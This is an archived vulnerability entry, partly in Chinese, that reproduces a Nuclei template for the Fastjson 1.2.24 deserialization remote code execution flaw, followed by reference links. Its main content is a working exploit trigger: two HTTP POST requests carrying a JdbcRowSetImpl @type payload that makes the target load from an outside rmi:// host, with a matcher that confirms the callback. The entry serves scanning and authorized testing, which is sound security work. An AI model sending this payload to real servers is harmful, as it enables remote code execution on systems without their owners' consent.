---
title: 'fastjson-1-2-24-rce: Fastjson 1.2.24 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-24-rce.yaml
biupoc_url: https://poc.biu.life/ti/KPVTPrUyOvI_wE0ve_7LEJuN8OwUxd4ZpYqFEUrerrIn3rX57qUzuhv5LDFT89xEj3tRJN5vjddoFgfh7sf8AvHwAqoIYik-D9UBcuBJ3w
references:
- https://github.com/vulhub/vulhub/blob/master/fastjson/1.2.24-rce/README.md
- https://www.cnblogs.com/Junglezt/p/18137413
- https://s4e.io/tools/fastjson-1-2-24-rce-vulnerability-detection-scanner
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://blog.csdn.net/weixin_50853870/article/details/141413985
- https://cloud.tencent.com/developer/article/2645027
- https://wiki.scuctf.com/ctfwiki/web/2.java%E5%AE%89%E5%85%A8/fastjson/fastjson/
- https://www.anquanke.com/post/id/239867
- https://y4er.com/posts/fastjson-learn/
- https://0727.site/Fastjson1.2.22%20RCE-2/
- https://windeskybb.work/archives/f72edc77-7309-4008-a129-f4afc5a050c3
- https://blog.takake.com/posts/24779/
---

# fastjson-1-2-24-rce: Fastjson 1.2.24 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KPVTPrUyOvI_wE0ve_7LEJuN8OwUxd4ZpYqFEUrerrIn3rX57qUzuhv5LDFT89xEj3tRJN5vjddoFgfh7sf8AvHwAqoIYik-D9UBcuBJ3w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.24 is susceptible to a deserialization remote code execution vulnerability.

## PoC

```yaml
id: fastjson-1-2-24-rce

info:
  name: Fastjson 1.2.24 - Remote Code Execution
  author: zh
  severity: critical
  description: Fastjson 1.2.24 is susceptible to a deserialization remote code execution vulnerability.
  reference:
    - https://github.com/vulhub/vulhub/tree/master/fastjson/1.2.24-rce
    - https://www.freebuf.com/vuls/208339.html
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 2
  tags: fastjson,rce,deserialization,oast,vulhub,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
            "b":{
                "@type":"com.sun.rowset.JdbcRowSetImpl",
                "dataSourceName":"rmi://{{interactsh-url}}/Exploit",
                "autoCommit":true
            }
        }
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"com.sun.rowset.JdbcRowSetImpl",
           "dataSourceName":"rmi://{{interactsh-url}}/Exploit",
           "autoCommit":true
        }

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: word
        condition: and
        words:
          - "Internal Server Error"
          - "500"
# digest: 4b0a00483046022100926f10cb8aa0fcc2eb87e48440e3dafb7a321c8542835cb19b6d37255ab15def022100906444e4b44e5298c2ee45a0284196d0243a1ae2074da6d30b0c360c1a806c4e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-24-rce-fastjson-1-2-24-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-24-rce-fastjson-1-2-24-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-24-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/fastjson/1.2.24-rce/README.md
- https://www.cnblogs.com/Junglezt/p/18137413
- https://s4e.io/tools/fastjson-1-2-24-rce-vulnerability-detection-scanner
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://blog.csdn.net/weixin_50853870/article/details/141413985
- https://cloud.tencent.com/developer/article/2645027
- https://wiki.scuctf.com/ctfwiki/web/2.java%E5%AE%89%E5%85%A8/fastjson/fastjson/
- https://www.anquanke.com/post/id/239867
- https://y4er.com/posts/fastjson-learn/
- https://0727.site/Fastjson1.2.22%20RCE-2/
- https://windeskybb.work/archives/f72edc77-7309-4008-a129-f4afc5a050c3
- https://blog.takake.com/posts/24779/
